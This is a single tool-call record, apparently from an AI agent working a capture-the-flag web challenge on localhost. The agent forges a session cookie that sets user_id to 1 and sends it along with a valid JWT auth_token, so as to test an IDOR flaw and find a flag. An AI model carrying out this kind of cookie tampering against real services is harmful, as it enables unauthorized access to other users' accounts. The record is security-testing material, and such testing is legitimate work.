# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 篡改session cookie中user_id为1并携带原始有效auth_token访问dashboard验证IDOR

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to decode tool if manual analysis fails","directly_call_identifier":"tamper_session_cookie_idor_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxfQ.ahgMQg.tampered_signature_placeholder","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32793/dashboard"},"human_readable_thought":"篡改session cookie中user_id为1并携带原始有效auth_token访问dashboard验证IDOR","next_movements":[{"id":"tamper_session_cookie","op":"doing"}]}
```

